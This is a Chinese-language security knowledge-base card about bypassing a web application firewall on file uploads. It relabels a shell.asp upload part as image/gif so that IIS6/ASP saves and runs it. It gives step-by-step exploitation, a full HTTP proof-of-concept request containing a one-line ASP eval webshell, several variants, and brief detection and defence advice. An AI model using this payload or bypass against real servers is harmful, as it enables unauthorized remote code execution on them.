---
id: web-generic-file-upload-waf-content-type-mime-trust-upload-bypass
title: WAF 按 multipart part 的 Content-Type 判定文件类型：把 shell.asp 的 part MIME 改为 image/gif 即可放行落盘
type: scenario
domain: web
path: web/generic/file-upload
technique: waf-part-content-type-mime-trust-upload-bypass
tags:
- web
- file-upload
- waf-bypass
- content-type
- mime
- iis6
- asp
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1539
  verified_at: '2026-12-22T16:37:07+08:00'
  notes: 已对照原文与 13 图核对：part 的 Content-Type 由 application/octet-stream 改为 image/gif、filename 保持 shell.asp，响应 File shell.asp Success Upload !（Server Microsoft-IIS/6.0、X-Powered-By ASP.NET），与卡一致；原文未给 WAF 名称与版本，按图片放行为合理推断；dedup related 候选为后端信任上传类型字段的反方向，非同链。未在目标环境复跑。
url: /docs/web/generic/file-upload/web-generic-file-upload-waf-content-type-mime-trust-upload-bypass/
draft: false
kb_aliases:
- 修改 Content-Type 绕过 WAF 上传
- MIME 类型改 image/gif
- WAF 信任 Content-Type
- part Content-Type 绕过
- 上传 MIME 伪装绕 WAF
---

## 一句话结论

上传 multipart 请求中，文件 part 的 `Content-Type` 被 WAF 当作文件类型的判定依据：把 `filename="shell.asp"` 的 part 类型从 `application/octet-stream` 改成 `image/gif`，WAF 即按图片放行、不再检查 `.asp` 后缀/内容，而后端仍按 `filename` 的 `.asp` 落盘并由 IIS6/ASP 解析执行。

## 原理

- multipart 每个 part 头里都有一行客户端自报的 `Content-Type`（浏览器按扩展名猜的提示值，完全可伪造）。
- 部分 WAF/检测引擎为降低误报，对 `Content-Type: image/*` 的 part 直接跳过或放宽后缀/内容检查，把「part 的 MIME」当成了文件类型的事实。
- 攻击者只需在代理里把上传 part 的 `Content-Type` 改成 `image/gif`（或其他图片类型），filename 仍保持 `shell.asp`：WAF 视为图片放行；后端不读 part 的 Content-Type，按 `filename` 后缀保存，原文 Win2k3 + IIS6.0 + ASP 环境响应 `File shell.asp Success Upload !`。
- 与「后端只信 `$_FILES['type']`」的 MIME 信任绕过方向相反：本卡骗的是 WAF 的检测逻辑，后端并没有类型校验；两者可同时存在。

## 触发条件

- 上传点前置 WAF，且该 WAF 以 part 的 `Content-Type` 为图片时跳过/放宽上传检测；
- 后端按 `filename` 后缀落盘且 `.asp` 可解析执行（原文 IIS6.0 + ASP）；
- 攻击者可改包。

## 利用步骤

1. 正常上传 `shell.asp`（part 类型 application/octet-stream）确认被 WAF 拦截。
2. 只把该 part 的 `Content-Type` 改为 `image/gif`，filename 仍为 `shell.asp`，正文为 ASP webshell。
3. 发送：WAF 按图片放行，后端按 shell.asp 落盘。
4. 访问上传路径确认执行。

## PoC

```http
POST /form/ HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="file1"; filename="shell.asp"
Content-Type: image/gif

<%eval request("a")%>
------x--
```

原文响应：`File shell.asp Success Upload !`（Server: Microsoft-IIS/6.0，X-Powered-By: ASP.NET）。

## 变体与关联

- 关联：[[web-generic-file-upload-content-type-trust-bypass]]（后端只信 part Content-Type 的反方向）、[[web-generic-file-upload-dcr-cms-admin-upload-content-type-trust]]、[[web-generic-file-upload-content-type-subtype-extension-ashx]]（按 Content-Type 子类型生成后缀）、[[web-generic-file-upload-multipart-quoted-subtype-content-type-bypass]]（Content-Type 语法变形）。
- 变体：`image/jpeg`、`image/png`、`image/gif` 逐一尝试；也可同时改顶层 Content-Type，或把图片文件头拼进文件内容以配合内容检测。
- 边界：WAF 若以文件内容魔数/后缀为准而非 part MIME，则失效；原文未给出 WAF 名称与版本，只以 IIS6.0/ASP 截图证明落盘。

## 检测与防御

- 检测：`Content-Type` 为图片而 filename 为脚本后缀的 part；MIME 与扩展名/魔数不一致的上传。
- 防御：WAF 不信任客户端 part `Content-Type`，以 filename 后缀 + 文件魔数联合判定；后端做服务端类型校验与随机重命名；上传目录禁止脚本解析。
